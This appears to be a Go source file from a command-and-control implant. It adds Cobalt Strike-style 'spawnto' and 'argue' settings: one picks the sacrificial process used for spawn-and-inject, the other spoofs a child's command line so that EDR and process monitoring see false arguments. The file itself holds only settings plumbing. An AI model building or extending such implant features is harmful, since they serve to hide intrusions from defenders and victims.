//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"strings"
	"sync"
)

// Operator-controlled spawn settings, the equivalent of Cobalt Strike's
// `spawnto` and `argue`.
//
// spawnto names the process image used as the sacrificial host for
// spawn-and-inject techniques. It exists per task (`spawn` already takes a
// target) but was not settable as a session default: every hollow/spawn call
// fell back to a random host from a fixed pool, so an operator could not keep a
// host that blends into the target's baseline.
//
// argue rewrites the command line a child would expose in PEB->ProcessParameters
// (and therefore in Task Manager, WMI Win32_Process and EDR process telemetry)
// while CreateProcess still executes the real image. It is a post-create PEB
// write, so it needs the (already suspended) child.
var (
	spawnMu      sync.RWMutex
	spawnToImage string
	argueLine    string
)

// spawnTargetOrDefault resolves the image a spawn-style injection should use:
// the per-task target when given, else the session's spawnto, else the caller's
// random-host pool (empty string).
func spawnTargetOrDefault(taskTarget string) string {
	if t := strings.TrimSpace(taskTarget); t != "" {
		return t
	}
	spawnMu.RLock()
	defer spawnMu.RUnlock()
	return spawnToImage
}

// currentArgue returns the argument line to plant in a child's PEB, or "" when
// argue is disabled.
func currentArgue() string {
	spawnMu.RLock()
	defer spawnMu.RUnlock()
	return argueLine
}

func setSpawnTo(image string) {
	spawnMu.Lock()
	defer spawnMu.Unlock()
	spawnToImage = strings.TrimSpace(image)
}

func setArgue(line string) {
	spawnMu.Lock()
	defer spawnMu.Unlock()
	argueLine = line
}

// decaySpawnHosts is the documented fallback ladder: an operator-supplied image
// that does not exist must not silently disable injection, so callers prepend it
// to the default pool. Empty entries are dropped so an unset spawnto keeps the
// pool unchanged.
func decaySpawnHosts(primary string, pool []string) []string {
	primary = strings.TrimSpace(primary)
	if primary == "" {
		return pool
	}
	out := make([]string, 0, len(pool)+1)
	out = append(out, primary)
	for _, h := range pool {
		if h == primary {
			continue
		}
		out = append(out, h)
	}
	return out
}
